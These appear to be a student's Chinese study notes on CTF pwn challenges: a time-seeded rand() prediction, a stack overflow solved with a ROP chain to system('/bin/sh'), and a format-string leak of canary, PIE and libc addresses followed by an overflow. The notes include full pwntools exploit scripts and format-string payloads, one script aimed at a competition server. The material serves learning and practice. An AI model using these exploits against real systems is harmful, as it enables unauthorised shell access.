- [[#Question CTF Pwn方向题目笔记|Question CTF Pwn方向题目笔记]]
	- [[#Question CTF Pwn方向题目笔记#$\color{yellow}{补充：pwn题目分析标准流程}$|$\color{yellow}{补充：pwn题目分析标准流程}$]]
	- [[#Question CTF Pwn方向题目笔记#Week 1|Week 1]]
		- [[#Week 1#危险的gets|危险的gets]]
		- [[#Week 1#幸运星|幸运星]]
	- [[#Question CTF Pwn方向题目笔记#Week 2|Week 2]]
		- [[#Week 2#stackoverflow|stackoverflow]]
			- [[#stackoverflow#exploit利用|exploit利用]]
			- [[#stackoverflow#2025.12.18补充：第二次看这道题，依然不知道怎么写代码。只好慢慢地以第一人称视角进行攻击的思路撰写：|2025.12.18补充：第二次看这道题，依然不知道怎么写代码。只好慢慢地以第一人称视角进行攻击的思路撰写：]]
			- [[#stackoverflow#终于终于，复现了！！！自己做到了攻击了第一个系统！|终于终于，复现了！！！自己做到了攻击了第一个系统！]]
	- [[#Question CTF Pwn方向题目笔记#Week 3|Week 3]]
		- [[#Week 3#fmt|fmt]]
			- [[#fmt#关于查防护工具的使用|关于查防护工具的使用]]
			- [[#fmt#个人思考1|个人思考1]]
			- [[#fmt#补充知识点fmt vuln|补充知识点fmt vuln]]
			- [[#fmt#个人思考2|个人思考2]]
			- [[#fmt#试运行|试运行]]
			- [[#fmt#思考如何利用这个漏洞中...|思考如何利用这个漏洞中...]]
			- [[#fmt#官方exp复现：|官方exp复现：]]
			- [[#fmt#好了，至此，终于把三个地址全部确认了。|好了，至此，终于把三个地址全部确认了。]]
			- [[#fmt#后面想了想，完全不知道   的复现，PIE地址和之前程序一样，但是我们作为新接触到题目的，并不敢保证这就是PIE地址，所以我们需要验证|后面想了想，完全不知道   的复现，PIE地址和之前程序一样，但是我们作为新接触到题目的，并不敢保证这就是PIE地址，所以我们需要验证]]
			- [[#fmt#现在既然确定是PIE地址了，就该在exp计算出基址，但是不知道固定偏移，怎么办呢|现在既然确定是PIE地址了，就该在exp计算出基址，但是不知道固定偏移，怎么办呢]]
			- [[#fmt#最终payload构建过程：|最终payload构建过程：]]
			- [[#fmt#这里再插个小知识点，我发现本地到最后会EOF，这是因为本地process用的是本地的libc，所以和靶机环境不一样，可以用这个|这里再插个小知识点，我发现本地到最后会EOF，这是因为本地process用的是本地的libc，所以和靶机环境不一样，可以用这个]]


# Question CTF Pwn方向题目笔记

## $\color{yellow}{补充：pwn题目分析标准流程}$

> [!CAUTION]
>
> <font size=4 color=red>pwn题目分析标准流程</font>
>
> 1. 先DIE检测后再丢进对应的IDA
> 2. 用checksec看防护
> 3. 试着运行一下
> 4. 动态调试

> [!CAUTION]
>
> linux下写代码的工具：
>
> 1. **VIM**
> 2. **nano**
> 3. **gedit**
> 4. **VS code**
>
> 主力：vscode，备用：vim，应急：nano

> [!CAUTION]
>
> gdb调试程序：
>
> 1. n，执行下一行代码，不进函数
> 2. s，执行下一行代码，进入函数内部
> 3. c，继续执行直到遇到断点或程序结束

## Week 1

### 危险的gets

注意，这里的后续ROP可能函数入口点和xswctf的ezzzz_stackflow入口点不一样，虽然二者利用原理都是一样的，但是因为每个程序的栈布局各有差异，所以需要实地考察，不可一个模板套到底

### 幸运星

这是一道伪随机数函数rand的破解题目，先拓展一下知识：

> [!IMPORTANT]
>
> <font size=4 color=yellow>伪随机数漏洞拓展</font>
>
> 在C程序中，rand()是伪随机，用srand()设置种子，如果种子可预测（如`srand(time(0))`），就能重现随机数序列
> **应用：预测生成的验证码、随机令牌等**
>
> 个人方法：如果知道连续生成的几个rand()值，可用工具（如`randcrack`）或暴力破解种子（种子范围小，如时间戳）
>
> 可是我们看IDA，不难发现这玩意儿用的是rand函数，而且srand也可以看到，是用time(0)

根据IDA伪代码，可以看到预测用的函数是rand，而且也可以看到srand设置的种子是time(0)，即当前时间戳。于是可以根据对应的算法（**rand随机数取模53+7**）在exp中复现，

在python中，可以用ctypes模块中的CDLL函数加载libc文件（最好是题目提供的），然后调用srand和rand进行随机数生成，接着再写程序连续发送50个随机数就搞定了！！！

## Week 2

### stackoverflow
>[题目附件](/attach/pwn)

- 先运行一下，试着试着可以找出规律
- ![1.png](<../content/binary/PersonalPwnWpCTF/？CTF/img/1.png>)
- ![sp20251210_151340_398.png](<../content/binary/PersonalPwnWpCTF/？CTF/img/sp20251210_151340_398.png>)

- **可以发现，在最后的那里存在栈溢出漏洞**
- 逆向后用字符串查找(shift+F12),找到存在漏洞的地方
- ![3](<../content/binary/PersonalPwnWpCTF/？CTF/img/3.png>)

$\color{yellow}{ps: 这里就不会了}$

- 看一下wp, wp提示有两条路径

![4](<../content/binary/PersonalPwnWpCTF/？CTF/img/4.png>)
![5](<../content/binary/PersonalPwnWpCTF/？CTF/img/6.png>)
ps:可以找到偏移量(与rbp(栈基址)的位置关系)

![7](<../content/binary/PersonalPwnWpCTF/？CTF/img/7.png>)
$\color{red}{ps:这里当时无法理解}$

- 去了解了一下，自己的理解如下:

> $\color{yellow}{tmp\_buf2在栈中位置更低(距离rbp偏移0x12F字节)}$
>
> > 补充：0x12F怎么知道是多少字节？
> > 用python print打印出来即可
> > ![8](<../content/binary/PersonalPwnWpCTF/？CTF/img/8.png>)
>
> ![9](<../content/binary/PersonalPwnWpCTF/？CTF/img/9.png>)
>
> > ## $\color{yellow}{** 误区与自己的疑惑点解决 **}$
> >
> > 1. 栈基址(rbp)在一个函数内通常是固定的，而栈顶在随pop和push不断变化
> > 2. 栈在内存中向低地址增长
> > 3. rbp指向高地址，位于栈中偏下的位置，栈顶在上方（低地址），栈向下生长就是rsp向低地址移动。
> > 4. ![8](<../content/binary/PersonalPwnWpCTF/？CTF/img/10.png>)
> > 5. ![8](<../content/binary/PersonalPwnWpCTF/？CTF/img/11.png>)
> > 6. **ret** 是返回地址，在调用函数时被压入栈中，位于rbp上方（低地址处）（**这里的上方指的是更靠近原始栈顶（低地址）**，我服了，**在压栈顺序上 `ret` 先于`rbp`被压入**）



> ### $\color{yellow}{tmp\_buf1的溢出更有用}$
>
> $\color{yellow}{-}$ temp_buf1更接近rbp，溢出后更容易**精确控制** ` ret` **之后的数据**  (比如函数返回后的栈帧/参数等)
> $\color{yellow}{-}$ 在漏洞利用中，如果能覆盖`ret` 之后的数据，可能可以**修改函数参数**，比如将system函数的参数改为 `/bin/sh` 的地址。

#### exploit利用

![8](<../content/binary/PersonalPwnWpCTF/？CTF/img/12.png>)

```python
from pwn import *
context(arch = "amd64" , os = "linux")   # , log_level = "debug")
# context.terminal = ['cmd.exe','/c','start','wsl.exe','-d','Ubuntu-22.04']
io = process("./stackoverflow")
# io = gdb.debug("./stackoverflow","""
# b main
# c
# """)
pop_rdi_ret                     =  0x0000000000401332    # 这一步参加下方图片1
bin_sh                          =  0x00000000004035c8    # /bin/sh的地址
system                          =  0x000000000040132D    # system 的地址
def attack1():
    	# encode默认参数是utf-8, 使用encode时, 无论是什么参数, 转换后结果都是bytes
        io.sendlineafter(b"u can now awaken your power", str(1).encode())
        io.sendlineafter(b"[Yes/No]!,", b"No")
        # 到达栈溢出漏洞利用点
        # 构建payload
        # 第一步:
        # 触发power=1分支
        # read函数允许阅读0x50的字节会导致栈溢出，先用A填充到返回地址ret
        payload                         =  b"A"*0x13 + p64(0) + p64(pop_rdi_ret)
        # 这里的p64(0)是因为要 覆盖 rbp的值，然后下一个8字节就是返回地址ret(ROP链开始)
        # p64(pop_rdi_ret)用于覆盖栈上的返回地址, 需要先调试确定。
        
        # 第二步:
        # 后面的一串都是ROP链片段，目的是调用system("/bin/sh")
        payload                         += p64(bin_sh) + p64(system)
        # 固定的ROP链逻辑: 
        # 1,pop rdi; ret  从栈弹出下一个值到rdi
        # 2,bin_sh(字符串地址)   被弹出到rdi作为参数
        # 3,system(函数地址)    上一步ret后执行system(rdi)
        io.sendafter(b"pls show the GOD your power !,",payload)
def attack2():
        io.sendlineafter(b"u can now awaken your power",str(2).encode())
        io.sendlineafter(b"do sth you want\x0a!,",b"1")
        io.sendafter(b"!,",b"A"*0x138)
attack1()
io.interactive()
```

<font size=5 color=yellow>**额外知识点补充**</font>

- pop rdi; ret  是ROP链中传递第一个参数的gadget(针对本题)
- - x64传参约定: 第一个参数用rdi寄存器。这条指令从栈上弹出值到rdi， 然后ret继续执行下个gadget，用于构造函数调用。**`rdi`** **是x64架构下的一个通用寄存器** ，在函数调用时专门用于传递**第一个参数**
  - gadget是**以`ret`结尾**的**短指令序列**，用于拼凑ROP攻击链
  - ROP链是；利用**程序中已有的代码片段(gadget)**拼接成的攻击代码，用于绕过DEP(禁止执行栈数据)
  - *原理* : **通过控制栈指针，连续ret到多个gadget，实现任意操作(如调用system函数)**
- **ROP链：**通用攻击技术
- **gadget：**通用构建单元
- **pop rdi; ret：**通用x64传递gadget
- **p64函数** 固定 生成 **8字节(64位)** 可以**完整覆盖** 原返回地址（p64(就是为覆盖地址设计的)）
- **x64架构下返回地址`ret`是8字节**
- **ret: ** 从栈顶弹出返回地址，并跳转到该地址

> [!IMPORTANT]
>
> ## 汇编代码学习
>
> ### *pop*的意思是 把栈顶的数据取出，放到指定位置， pop+放的位置，比如pop rdi，放到rdi寄存器
>
> ### *pop rdi;ret* 是两行命令，以下写法等价:
>
> ```assembly
> pop rdi
> ret
> 
> pop rdi; ret
> ```
>

> [!IMPORTANT]
>
> `x/gx`**是GDB查看内存的命令**，格式如下：
>
> x/[数量]\[格式][单位] 地址或表达式
>
> | 格式            | 单位 |
> | --------------- | ---- |
> | x：十六进制     | b：字节（1字节） |
> | d：十进制       | h：半字（2字节） |
> | u：无符号十进制 | w：字（4字节） |
> | s：字符串       | g：巨字（8字节）【x64常用】 |
> | i：指令（反汇编） | |
>
> 比如x/10gx $rsp（从rsp开始，显示10个8字节内存内容）
>
> 魔法数字（用于检验是否覆盖成功: 0xdeadbeefcafebabe）

<font size=5 color=yellow>**额外工具使用补充**</font>

```
ROPgadget --binary ./file | grep "pop rdi"   # Linux环境下的指令

在exp中用p.proc.pid显示进程ID，然后暂停程序(input)，打开gdb调试，gdb -p <进程ID>    注意，这个只能是本地的
```



![图片1](<../content/binary/PersonalPwnWpCTF/？CTF/img/13.png>)

<font size=5 color=yellow>**自己的额外思维拓展**</font>

- 若先放system地址: pop rdi会把它当成数据弹出到rdi, 然后ret执行bin_sh地址(不是代码)
- **如果程序中没有"/bin/sh"字符串怎么办**，解决方法见下:
  ![5](<../content/binary/PersonalPwnWpCTF/？CTF/img/14.png>)

#### 2025.12.18补充：第二次看这道题，依然不知道怎么写代码。只好慢慢地以第一人称视角进行攻击的思路撰写：

首先，拿到这道题，我们可以看到有一个64位的elf文件，先检查一下防护机制，可以发现，除了NX，其他防护都没开，结合题目，可以初步结合IDA判断是栈溢出，溢出点在buf1与buf2。
![1.png](<../content/binary/PersonalPwnWpCTF/？CTF/img/1.png>)

> [!TIP]
>
> 这里需要补充一下，为什么栈溢出溢出点在这里，因为**read允许读80字节，但tmp_buf1只有15字节，所以是明显的栈溢出**。**最好要看是否覆盖成功还是得先执行一下    c，然后再看**

现在问题是要如何判断溢出位置，即**buf1到rbp的距离是多少**。根据IDA中的结果，距离0x13字节。

先确定需要什么东西：pop rdi; ret gadget地址、/bin/sh字符串地址、system函数地址，然后开始查找这些地址
```
ROPgadget --binary ./pwn | grep 'pop rdi'
strings -t x ./pwn | grep '/bin/sh'    这里得到 25c8 /bin/sh，但是通过gdb ./pwn
x/s 0x4025c8时发现查看不到/bin/sh的值（x/s 可以查看地址的值）
这里先补充一下，得到的 25c8 是相对于文件的偏移，在没有启用PIE的elf中，程序运行时基址为0x40000，所以加上之后，就是0x4025c8
objdump -d ./pwn | grep 'system'
```

这里出现问题了。但是所幸我们成功得到了pop rdi的地址：`0x401332`和system的地址：`0x40132D`。我们换一种思路：`objdump -s | grep -B2 -A2 "/bin/sh"`，也可以不用B2 A2（加上的目的是为了看全部）可以看到/bin/sh确实是存在的，所以从开头的0x4035c0开始数，偏移为8，所以为0x4035c0+8为`0x4035c8`，验证的话可以通过gdb，然后查看x/s这个地址是不是/bin/sh，结果是是的！所以三个地址都找到了。

> [!tip]
>
> （2025.12.19晚上）这里刚刚自己自己手工复现时，发现如果不看wp的话自己找溢出点，可以从IDA的0x13得到填充到rbp前的偏移。可是attch调试后发现rbp值并不是0x0（p64(0)或者A的hex），后来了解到**b'A'只是填充到rbp前，要覆盖rbp的值还要再填8字节才行**
>
> 然后后面了解到**劫持控制流**，就是**让程序跳转到我们想让CPU执行的代码**，而不是程序原本要执行的代码。
>
> 

**现在该构建ROP链并确定溢出偏移：**

先计算偏移：先填充至`rbp`前，然后p64(0)覆盖rbp（8字节）**这里需要补充一下，p64用于将整数打包成小端序的8字节（64位）字节串。因为rbp占8字节**，覆盖完rbp后，下一个8字节就是返回地址，我们要控制返回地址，所以必须写一个有效的地址进去。这里的pop rip会从rsp弹出8字节到rip（指令指针），rsp向下移动8字节，指向rbp+16。

**说一下为什么需要p64写pop rdi：**因为**x64调用约定**规定，函数第一个参数通过**rdi寄存器传递**，直接覆盖返回地址为system不行（rbp和ret（返回地址）是挨在一起的），因为system函数会从rdi取参数，而rdi的值无法控制，所以要修改为/bin/sh。

所以基本的攻击流程是这样的：

[rbp] = p64(0)
[返回地址] = pop_rdi_ret   ← 覆盖了正常的返回地址
[下一个8字节] = bin_sh地址
[再下一个8字节] = system地址

当函数执行完函数后，执行ret时，

1. 会先从返回地址处弹出值到**rip**（指令指针），此时弹出的是pop_rdi_ret的地址，然后CPU会跳转到这个地址执行代码
2. 然后会执行pop rdi; ret。pop rdi会从栈弹出bin_sh地址到**rdi**寄存器，ret再从栈弹出system地址到**rip**，跳转到system
3. 然后会执行system，这时候rdi已经是/bin/sh地址，然后就会执行system('/bin/sh')

#### 终于终于，复现了！！！自己做到了攻击了第一个系统！

---

---

---

## Week 3

### fmt

> **题目附件: ** [fmt](<../content/binary/PersonalPwnWpCTF/？CTF/attach/fmt.zip>)

#### 关于查防护工具的使用

> [!NOTE]
>
> <font size=4 color=ligblue>关于查防护的工具使用:</font>
>
> 可以用**DIE**也可以用**checksec**，不过checksec可能更常用(因为pwntools自带)
> ```python
> from pwn import *
> print(checksec("./binary"))
> ```
>
> <font size=4 color=ligblue>看个人习惯</font>

#### 个人思考1

自己先看看IDA反编译后的伪代码，看到了`read(0, buf, 0x40uLL);`，感觉有戏，先调用python发现**0x40**是**64字节**，**远小于**数组buf的104。
有注意到**scanf**函数，但是是%d，不是%s，不会导致栈溢出

也有注意到getchar，但是getchar不会导致栈溢出。继续往下看，是一个选择语句，里面有三个函数，依次点开看，发现有printf，结合题目提示
```text
谁告诉你printf只用一个参数的！
```

联想到很有可能是<font size=5 color=white>**格式化字符串漏洞**</font>，
#### 补充知识点fmt vuln

<font size=5 color=yellow>**补充知识点: fmt vuln or FSB**</font>

> ```c
> char buf[16];
> scanf("%s", buf);
> printf(buf);
> ```
>
> **漏洞点：**
>
> - 读内存（泄露地址）
>
>   > 用 **`%p`** **`%x`** **`%s`** 泄露栈/libc地址  <font size=4 color=ligblue>**libc地址是libc库在内存中的加载地址，是C标准库，知道了这个，就能算出libc中所有函数(如 `system`、`puts`和字符串(如`/bin/sh`)的实际地址)**</font>
>   > $\color{yellow}{泄露libc地址是pwn题的关键步骤}$
>   >
>   > 1. 开了PIE/ASLR → 地址随机
>   > 2. 但通过漏洞泄露一个已知函数(如`puts`)的实际地址
>   > 3. 减掉该函数在libc中的偏移 → 得到libc基址
>   > 4. 然后算`system`和`/bin/sh`的地址
>   >
>   > ```python
>   > payload = b'%p.' * 10
>   > ```
>
> - 写内存（覆盖返回值）
>
>   > 用`%n`向任意地址写入数据
>   > ```python
>   > payload = b'%{}c%{}$n'.format(0xdead, offset)
>   > ```
> - 篡改GOT
>
> > 写`printf@got`为system地址，触发shell

#### 个人思考2

在greet函数中，发现有返回printf(a1)，推测这里为漏洞点。
#### 试运行

![4](<../content/binary/PersonalPwnWpCTF/？CTF/img/15.png>)
#### 思考如何利用这个漏洞中...

![8](<../content/binary/PersonalPwnWpCTF/？CTF/img/16.png>)

| **Canary**    | 泄露             | 覆盖时填回原值   |
| ------------- | ---------------- | ---------------- |
| **PIE**       | **泄露代码地址** | **算gadget地址** |
| **ASLR/libc** | **泄露libc地址** | **算system地址** |

ps: fmt可以绕过所有保护机制

<font size=6 color=ligblue>注意，开启了PIE、libc保护的程序每次运行时基址随机，但代码段，数据段，libc函数，gadget的偏移是固定的</font>

刚刚checksec了一下，发现保护全开了。。。只能看wp了

```
flag != 4660
```

**题⽬存在溢出，需要令flag=0x1234后才可以进⼊溢出部分**
4660转0x1234: python下输入hex(4660)

```文本
那么思路就很明确了，第⼀次fmt先泄露canary，pie，libc
根据pie获得flag的地址，第⼆次fmt修改flag的值
最后进⾏溢出打system("/bin/sh\x00")
```

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
格式化字符串漏洞 + 栈溢出漏洞利用脚本
详细注释版
"""

# 导入pwntools库，这是CTF中常用的二进制利用框架
from pwn import *

# 设置全局环境变量：架构为amd64（x86-64），操作系统为Linux
# 这样pwntools会生成对应的shellcode和使用正确的调用约定
context(arch='amd64', os='linux')

# ========== 连接到目标程序 ==========
# 有几种连接方式，通常先本地调试再远程攻击：

# 方式1：本地进程（调试用）
# io = process('./pwn')  # 启动当前目录下的pwn程序作为子进程

# 方式2：gdb附加调试（调试时取消注释）
# gdb.attach(io)  # 自动打开gdb并附加到进程，方便动态调试

# 方式3：远程连接（实际攻击用）
#io = remote("127.0.0.1", 8888)  # 连接到本地8888端口
io = remote("challenge.ilovectf.cn", 30000)  # 连接到比赛服务器

# ========== 加载二进制文件和库文件 ==========
# 加载目标程序的ELF文件，便于获取符号、节区等信息
elf = ELF('./pwn')  # 解析pwn程序的ELF结构

# 加载libc库文件（需要题目提供或使用相同版本的libc）
libc = ELF('./libc.so.6')  # 解析libc的ELF结构，用于计算偏移

# ========== 定义交互函数 ==========
def cmd(choice):
    """
    发送菜单选项的通用函数
    
    参数:
        choice: 菜单选项编号（整数）
    
    流程:
        1. 等待程序输出"Enter your choice: "提示
        2. 发送选项编号（转换为字节串）
    """
    io.recvuntil(b'Enter your choice: ')  # 阻塞直到收到指定字符串
    io.sendline(str(choice).encode())     # 发送选项并换行

def greet():
    """
    触发格式化字符串漏洞的函数
    
    对应程序中的greet功能，会执行:
        printf("hello, ");
        printf(user_input);  # 用户输入的name直接作为printf参数，存在格式化字符串漏洞
    """
    cmd(1)  # 假设选项1是greet功能

def modify(name):
    """
    修改名字的函数，用于触发第二次格式化字符串漏洞
    
    对应程序中的modify功能，可能用于修改某个name变量
    这里用格式化字符串漏洞来修改内存中的flag值
    """
    cmd(2)  # 假设选项2是modify功能
    io.recvuntil(b'Enter new name: ')  # 等待提示
    io.sendline(name)                  # 发送格式化字符串payload

def bye(payload):
    """
    触发栈溢出漏洞的函数
    
    对应程序中的bye功能，可能存在栈溢出漏洞
    用于发送最终的ROP链payload
    """
    cmd(3)  # 假设选项3是bye功能
    io.sendline(payload)  # 发送溢出payload，注意没有recvuntil，因为可能直接触发溢出

# ========== 第一步：泄露关键信息 ==========
# 程序开始运行时，先让用户输入名字，这个输入会被保存在栈上
io.recvuntil(b'Enter your name: ')  # 等待初始提示

# 构造格式化字符串payload，用于泄露三个关键地址：
# 使用"aaaa"作为标记，方便后续解析输出
# %9$p: 从格式化字符串的第9个参数读取一个指针（PIE地址）
# %25$p: 从第25个参数读取（Canary值）
# %27$p: 从第27个参数读取（libc地址）
# 这些偏移值是通过动态调试或多次尝试确定的
payload = b'aaaa%9$paaaa%25$paaaa%27$p'
io.sendline(payload)  # 发送payload，程序会保存这个字符串到栈上

# 调用greet函数，触发格式化字符串漏洞，打印泄露的信息
greet()

# 解析泄露的PIE地址
io.recvuntil(b'aaaa')  # 跳过我们发送的"aaaa"标记
# 接收14个字符（0x开头+12位十六进制，如"0x55a234567890"）
pie_leak = int(io.recv(14), 16)  # 将十六进制字符串转换为整数
# 计算PIE基址：泄露的地址减去已知的偏移量（通过IDA分析得到）
pie_base = pie_leak - 0x12f7
# 打印PIE基址信息（info会添加颜色和格式）
info("PIE base: " + hex(pie_base))

# 根据PIE基址计算flag变量的运行时地址
# 0x4010是flag变量在二进制文件中的偏移（从IDA中获取）
flag_addr = pie_base + 0x4010
info("Flag address: " + hex(flag_addr))

# 解析泄露的Canary值
io.recvuntil(b'aaaa')  # 跳过第二个"aaaa"标记
# Canary通常以00字节结尾，所以接收18个字符确保获取完整值
canary = int(io.recv(18), 16)
info("Canary: " + hex(canary))

# 解析泄露的libc地址
io.recvuntil(b'aaaa')  # 跳过第三个"aaaa"标记
libc_leak = int(io.recv(14), 16)  # 接收libc函数地址
info("Libc leak: " + hex(libc_leak))
# 计算libc基址：泄露的地址减去libc中该函数的偏移
# 0x21c87是泄露的函数（如__libc_start_main+231）在libc中的偏移
libc_base = libc_leak - 0x21c87
info("Libc base: " + hex(libc_base))

# 暂停执行，方便调试（需要时取消注释）
# pause()

# ========== 第二步：修改flag值 ==========
# 使用pwntools的fmtstr_payload自动生成格式化字符串攻击payload
# 参数12表示用户输入是格式化字符串的第12个参数（通过调试确定）
# {flag_addr: 0x1234}表示要向flag_addr地址写入值0x1234
# 这通常是为了满足某个条件检查，如if(flag==0x1234)
payload = fmtstr_payload(12, {flag_addr: 0x1234})
# 发送payload修改flag的值
modify(payload)
# 可能还需要调用greet验证修改是否成功或继续执行流程
greet()

# ========== 第三步：栈溢出执行system("/bin/sh") ==========
# 构造栈溢出payload

# 1. 填充到Canary之前
# 0x68是通过分析栈布局得到的偏移（从缓冲区开始到Canary的距离）
payload = b'a' * 0x68

# 2. 覆盖Canary（但保持原值，绕过栈保护检查）
# Canary必须保持原值，否则程序检测到Canary被修改会终止
payload += p64(canary)  # p64将整数打包为64位小端序字节串

# 3. 覆盖rbp（基址指针）
# 这里用8个'a'，值不重要，但需要8字节
payload += b'a' * 8

# 4. 构造ROP链
# 4.1 找到libc中的pop rdi; ret gadget地址
pop_rdi_addr = libc_base + next(libc.search(asm('pop rdi;ret'), executable=True))
payload += p64(pop_rdi_addr)  # 覆盖返回地址，从这里开始ROP

# 4.2 将/bin/sh字符串地址作为第一个参数
# 在libc中搜索/bin/sh字符串（libc中自带）
bin_sh_addr = libc_base + next(libc.search(b'/bin/sh\x00'))
payload += p64(bin_sh_addr)  # 这个值会被pop rdi指令弹出到rdi寄存器

# 4.3 添加ret指令用于栈对齐（Ubuntu 18+需要）
# system函数要求栈16字节对齐，有些情况下需要额外的ret指令
ret_addr = libc_base + next(libc.search(asm('ret;'), executable=True))
payload += p64(ret_addr)  # 只执行ret指令，用于调整栈指针

# 4.4 调用system函数
system_addr = libc_base + libc.sym['system']  # 获取system函数在内存中的实际地址
payload += p64(system_addr)  # 跳转到system函数，此时rdi=/bin/sh地址

# 5. 触发溢出
bye(payload)

# ========== 获得交互式shell ==========
# 如果攻击成功，程序会执行system("/bin/sh")
# interactive()让我们可以与shell交互（执行命令）
io.interactive()

# 注意：攻击成功后，可以通过以下命令验证：
# ls -la    # 列出目录
# cat flag  # 读取flag文件
# whoami    # 查看当前用户
```

#### 官方exp复现：

> [!IMPORTANT]
>
> 1. 先分析程序功能：
>    有三个功能菜单，根据IDA逆向后可以发现第一个输入存在**格式化字符串漏洞（用于泄露地址）**，bye功能函数存在**栈溢出漏洞（用于getshell）**
> 2. 
>
> > 关于payload = b'**aaaa%9\$paaaa%25\$paaaa%27$p**'的寻找方法：
> >
> > 首先，我们在输入1的时候，它会打印我们在第一步输入的名字 ，%p注入点就在输入名字的这里。此外%p.不加.也可以，只是好分割开好看。
> >
> > <font size=4 color=white>**PIE地址特征: **</font> 高位是0x55或0x56
> > <font size=4 color=white>**libc基址特征: **</font> 高位是0x7f(末尾跟的通常是8或9)，在同一次运行中，只会出现一次，且值较大。
> > <font size=4 color=white>**Canary地址特征: **</font> 通常以00结尾，通常位于
>
> > [!WARNING]
> >
> > **这些地址每一次运行的结果都不一样**
>
> ```python
> # 用这段代码可以试着打第一次地址
> from pwn import *
> 
> p = remote('challenge.ilovectf.cn', 30064)
> 
> p.sendlineafter(b'Enter your name: ', b'%p.'*20)
> p.sendlineafter(b'Enter your choice: ', b'1')
> 
> for i, j in enumerate(str(p.recvline()).split('.'), start=1):
>     print(i, j)
> ```
>
> ```
> 1 b'hello, 0x7ffd94fbc2f0
> 2 0x7f632066e8c0
> 3 (nil)
> 4 0x7
> 5 (nil)
> 6 0x7ffd94fbeb10
> 7 0x7ffd94fbe9c0
> 8 0x7ffd94fbea30
> 9 0x56267affe2f7
> 10 (nil)
> 11 0x100000000
> 12 0x70252e70252e7025
> 13 0x252e70252e70252e
> 14 0x2e70252e70252e70
> 15 0x70252e70252e7025
> 16 0x252e70252e70252e
> 17 0x2e70252e70252e70
> 18 0x70252e70252e7025
> 19 0x7f002e70252e
> 20 0x7f6320682b40
> 21 \n'
> ```
>
> 能发现其中的带有PIE地址特征的第  9  项，nil是0x0，也就是NULL指针
>
> ```python
> from pwn import *
> 
> p = remote('challenge.ilovectf.cn', 30064)
> 
> start = 18
> end = 28
> 
> test = (''.join([f'%{i}$p.' for i in range(start, end)])).encode()
> 
> p.sendlineafter(b'Enter your name: ', test)
> p.sendlineafter(b'Enter your choice: ', b'1')
> 
> for i, j in enumerate(str(p.recvline()).split('.'), start=start):
>     print(i, j)
> ```
>
> ```
> 18 b'hello, 0x32252e7024363225
> 19 0x7f002e702437
> 20 0x7f1a23af8b40
> 21 0x7f1a2373a479
> 22 0x23d13170
> 23 (nil)
> 24 (nil)
> 25 0x10be425849f6c600
> 26 (nil)
> 27 0x7f1a23718c87
> 28 \n'
> ```
>
> **这里可以找到Canary地址：0x10be425849f6c600，十分明显**
> 可以发现，里面有好几个符合libc地址的字符串。那该如何确定哪个才是真正的呢？
> 常见泄露点__libc_start_main+231的偏移就是0x21c87，
> 于是可以验证：`0x7f1a23718c87 - 0x21c87`，结果是`0x7f1a236f7000`，**完美对齐！**
> 于是到这里，就可以拿到泄露地址：
>
> 1. pie：偏移为9
> 2. Canary：偏移为25
> 3. libc：偏移为27
>
> > [!WARNING]
> >
> > **注意：要小心换行符在这个程序输出中也占一行，所以如果中间有涉及到跨行多次输出的，要注意换行的占位，以免偏移值算错**
> >
> > **此外，第一个payload的四个a是为了作为分隔标记，并且它们不会出现在地址中，不会被格式化字符串转义，也便于识别**
>
> 3. 计算关键地址
>    在前面拿到三个地址之后，可以开始进行计算了
>
> 首先先计算PIE基址，**PIE是Position Independent Executable，它可以让地址随机化，即每次运行的地址都不一样，为什么需要计算PIE基址呢？因为开启了PIE后，所有代码的地址都是相对的，需要计算绝对地址才能利用，先看个示例：**
>
> ```python
> # 没有PIE（位置固定）
> system_addr = 0x400520        # 直接写死
> 有PIE（地址随机）
> system_addr = pie_base + 0x1520     # 需要基址 + 偏移
> ```
>
> > [!IMPORTANT]
> >
> > **之前我们通过fmt漏洞得到的具有PIE表征的地址只是泄露的一个函数的地址，需要减去这个函数在IDA中分析得到的固定地址才能算出PIE的基址，而有了基址，就可以确定任意位置的真实物理地址**
>
> 如果泄露点不是main函数，则应使用gdb查看输出：
>
> ```python
> p = process('./pwn')
> gdb.attach(p, f'info sym {hex(pie_leak)}')
> pause()
> ```
>
> ![5](<../content/binary/PersonalPwnWpCTF/？CTF/img/1/5.png>)
>
> 最后能通过符号信息得到程序泄露的地址是main函数+247，最后，因为main函数自己距离二进制开头也有偏移，所以还要减去IDA中main函数的偏移。记住，都是十六进制。**这很重要**
>
> ![6.png](<../content/binary/PersonalPwnWpCTF/？CTF/img/6.png>)
>
> 最后，终上所述，得到PIE基址为：泄露地址 - hex(247) - 0x1200
>
> 现在开始计算libc（Canary不用算）：
> 首先，先说明为什么需要这个偏移：**因为在线运行得到的libc的地址是实际泄漏值，由于PIE防护的影响，得到的地址是变换的。所以为了更好使用libc中的system函数，需要计算得到基址，以确保在静态的libc查找并调用**
> 补充：程序没有调用system函数的时候也可以去libc中查找并利用。**而libc基址（每次程序运行都会被加载在程序的“内存地址空间中”）在内存中的位置也是随机的，原因在于开启了ASLR（地址空间布局随机化）保护，**
>
> > [!TIP]
> >
> > 这里先计算flag变量的运行时地址：
> > **在IDA中使用双击flag得到flag的地址**
> >
> > ```python
> > flag_addr = pie_leak + 0x4010
> > ```
>
> 由于CTF的特殊性，泄露的地址99％是`__libc_start_main+231`，所以libc基址是：
>
> ```
> libc_base = libc_leak - 0x21c87
> ```

#### 好了，至此，终于把三个地址全部确认了。

#### 后面想了想，完全不知道   的复现，PIE地址和之前程序一样，但是我们作为新接触到题目的，并不敢保证这就是PIE地址，所以我们需要验证

方法：

```
我们已经怀疑第九项是PIE地址泄露了，所以我们先gdb程序，然后输入starti，在程序入口处停下
然后输入vmmap查看地址范围，接着c运行程序，输入%9$p，然后查看地址是否在代码段。
代码段：vmmap输出Perm行 为  r-xp   的行

vmmap看到的代码段起始位置就是PIE基址，只是exp要自动化攻击，所以要计算PIE基址

（这里还学到一个小技巧，用于获取运行时的地址：disas greet（也可以是任意函数名）可以用于打有PIE保护的程序的断点）
```

这里解释一下为什么地址在代码段且符合PIE地址特征就是PIE泄露：
因为PIE开启时任何指令的运行时地址都 = PIE基址 + 固定偏移，在代码段范围内，说明它是指令地址，减去它在IDA中的文件的偏移就得到PIE基址。

#### 现在既然确定是PIE地址了，就该在exp计算出基址，但是不知道固定偏移，怎么办呢

我们可以先在gdb中调试计算出固定偏移，然后再把它写进exp中就行了
p/x 泄露地址 - 代码段起始（在gdb中执行）

![2.png](<../content/binary/PersonalPwnWpCTF/？CTF/img/1/2.png>)

so easy！

> [!IMPORTANT]
>
